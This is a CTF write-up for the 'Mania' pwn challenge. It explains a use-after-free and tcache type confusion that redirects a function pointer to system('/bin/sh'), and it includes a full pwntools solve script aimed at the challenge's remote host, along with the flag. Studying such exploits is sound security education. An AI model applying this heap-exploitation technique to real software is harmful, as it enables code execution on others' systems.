# Mania · Pwn · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{hYp0M&nic_3xplO1taTio4}`

## Challenge

> Poor Joe has been doing binary exploitation challenges for too long and has gone mad. Can you help him re-adapt to society and have a real conversation?

Remote: `nc 0agn86asl3d2.boroctf.com 44996`

Handout: `Mania.zip` — extracts to `chal` (x86-64 Linux ELF).

## Recon

Binary properties (`checksec`):
- Architecture: x86-64
- RELRO: Partial
- Stack canary: yes
- NX: yes
- PIE: **no** (base `0x400000`, fixed symbol addresses)
- Stripped: no

Because there is no PIE, every function address is known statically from the ELF symbol table — no leak required.

The binary is a menu-driven "social simulator" with five options:

| Option | Name | Effect |
|--------|------|--------|
| 1 | `imagine` | allocates an `imaginaryFriend` on the heap |
| 2 | `shatter` | frees the `imaginaryFriend` |
| 3 | `meet` | allocates a `realPerson` on the heap |
| 4 | `ghost` | frees the `realPerson` |
| 5 | `interact` | calls `realPerson->conversate()` |

Two key structs (both packed, both 72 bytes):

```
imaginaryFriend: [ rating (double, 8B) | title[32] | special_ability[32] ]
                  offset 0              offset 8     offset 40

realPerson:      [ firstName[32] | lastName[32] | void(*conversate)() (8B) ]
                  offset 0        offset 32       offset 64
```

Two interesting functions exist in the binary:
- `realConversation` at `0x401717` — the normal handler, prints a message.
- `idealConversation` at `0x401731` — calls `system("/bin/sh")`.

## Vulnerability / Key Insight

**Use-After-Free (UAF) + type-confusion via identical tcache bin.**

Both `imaginaryFriend` and `realPerson` are exactly 72 bytes. glibc's tcache (thread-local cache) is size-indexed: when a chunk is freed it returns to the bin for its size class, and the next `malloc` of that same size reclaims it — regardless of which struct type the caller thinks it's getting.

The globals `IF` (imaginaryFriend pointer) and `RF` (realPerson pointer) are **never cleared after free**. So after `ghost()` frees `RF`, option 5 (`interact`) still dereferences the stale `RF` pointer and calls `RF->conversate()` — a classic UAF.

The exploit turns this into a **controlled function-pointer overwrite** through type confusion:

- `imaginaryFriend.special_ability` occupies bytes 40–71.
- `realPerson.conversate` sits at bytes 64–71.
- Therefore `special_ability[24..31]` aliases directly onto `conversate`.

If after `ghost()` we call `imagine()`, the new `imaginaryFriend` lands in the same 72-byte chunk (tcache recycling). Writing a crafted value into `special_ability[24..27]` overwrites the low bytes of `conversate` — pointing it at `idealConversation` (`0x401731`) instead of `realConversation` (`0x401717`).

General lesson: **when two structs of the same malloc size share a tcache bin, a UAF on one can be exploited via the other**. In no-PIE binaries where all function addresses are known, this gives direct code execution without any information leak.

## Exploitation

### Step-by-step

**1. Allocate a `realPerson` — `meet()` (option 3).**

`malloc(72)` gives a fresh chunk. `conversate` is initialised to `realConversation` (`0x401717`).

**2. Free the `realPerson` — `ghost()` (option 4).**

The 72-byte chunk returns to the tcache. Crucially, the bytes at offset 64 (the `conversate` pointer value `0x401717`) are untouched in the freed chunk — tcache only overwrites the first 8 bytes (forward/backward pointers), and `conversate` sits at offset 64.

The stale `RF` global still points to this freed chunk.

**3. Allocate an `imaginaryFriend` — `imagine()` (option 1).**

`malloc(72)` reclaims the exact same chunk. We now fill `special_ability` (the field at offset 40–71) to overwrite `conversate`:

```
special_ability = b"A" * 24 + p16(0x1731) + bytes([0x40])
                #  pad to offset 64  ^low 2B  ^high byte
```

`fgets` writes our 27 bytes then places a NUL at byte 27 (absolute offset 67) — which is fine, because the pointer's fourth byte was already `0x00` (the address is `0x0000000000401731`).

Result: the chunk at offset 64 now holds `0x401731` = `idealConversation`.

**4. Call `interact()` — option 5.**

`RF->conversate()` dereferences the stale pointer, reads the overwritten function pointer at offset 64, and jumps to `idealConversation`, which executes `system("/bin/sh")`.

**5. Read the flag.**

```
cat /app/flag.txt
```

### Gotchas

- **`fgets` null-termination:** `fgets` for `special_ability` always writes a NUL one byte past the last input byte. Supply exactly 27 bytes (24 pad + 3 address bytes) so the NUL lands at offset 67 — harmlessly inside the zero-extended pointer. Do **not** supply a full 32 bytes; that would NUL-terminate into the next struct field and corrupt the read.
- **Menu desync from newlines:** overflowing the `special_ability` field beyond 31 chars causes a leftover newline to be consumed by the next `fgets` call (rating), breaking the menu loop. Keep the payload to ≤ 31 bytes.

### Final solve script

```python
#!/usr/bin/env python3
# Mania (BoroCTF Pwn 200) - UAF type-confusion single-byte/3-byte overwrite.
#
# imaginaryFriend (packed): double rating(8) + title[32] + special_ability[32]  = 72B
# realPerson      (packed): firstName[32] + lastName[32] + void(*conversate)()  = 72B
# Same malloc size -> same tcache bin.
#
# Chain:
#   meet()  -> RF chunk allocated, conversate = realConversation (0x401717)
#   ghost() -> free(RF) back to tcache (offset 64 conversate bytes untouched)
#   imagine -> malloc reuses same chunk; special_ability (off 40..72) overlaps
#              conversate (off 64). special_ability[24..] == conversate bytes.
#              Write 0x401731 (idealConversation) there. fgets null-terminates
#              one byte past, so supply 3 bytes (31 17 40) -> off 67 nulled (ok).
#   interact -> RF->conversate() == idealConversation() -> system("/bin/sh").
from pwn import *

context.binary = exe = ELF("/work/handout/mania_extracted/chal", checksec=False)
context.log_level = "info"

IDEAL = exe.symbols["idealConversation"]   # 0x401731

def conn():
    if args.REMOTE:
        return remote("0agn86asl3d2.boroctf.com", 44996)
    return process([exe.path])

io = conn()

def menu(c): io.sendlineafter(b"> ", c)
def meet(f, l):
    menu(b"3"); io.sendlineafter(b"firstName: ", f); io.sendlineafter(b"lastName: ", l)
def ghost(): menu(b"4")
def imagine(t, a, r=b"1.0"):
    menu(b"1"); io.sendlineafter(b"title: ", t)
    io.sendlineafter(b"ability: ", a); io.sendlineafter(b"rating: ", r)
def interact(): menu(b"5")

meet(b"a", b"b")
ghost()
# 24 pad + low 3 bytes of idealConversation -> overwrites conversate ptr
imagine(b"title", b"A" * 24 + p16(IDEAL & 0xffff) + bytes([(IDEAL >> 16) & 0xff]))
interact()

io.sendline(b"cat /app/flag.txt; cat flag.txt")
io.interactive()
```

Run with: `python3 solve.py REMOTE`

## Flag & Lesson

```
boroCTF{hYp0M&nic_3xplO1taTio4}
```

**Why it worked:** The binary allocated two different struct types from the same size tcache bin and left stale pointers alive after free. Because PIE was disabled, the target function address (`idealConversation`) was a known constant — no leak needed. The type-confusion between `imaginaryFriend.special_ability` and `realPerson.conversate` (both at the same heap region, offset 40–71 vs offset 64) let us overwrite the function pointer with a 3-byte write, redirecting control to `system("/bin/sh")`.

**General takeaway:** When exploiting UAF in no-PIE binaries: (1) map the freed chunk's layout against every other struct of the same size; (2) find fields that alias the target (function pointer, vtable entry, GOT slot) and measure the exact byte overlap; (3) craft a write that lands at that offset, respecting allocator book-keeping and `fgets`/`scanf` null-terminator constraints.
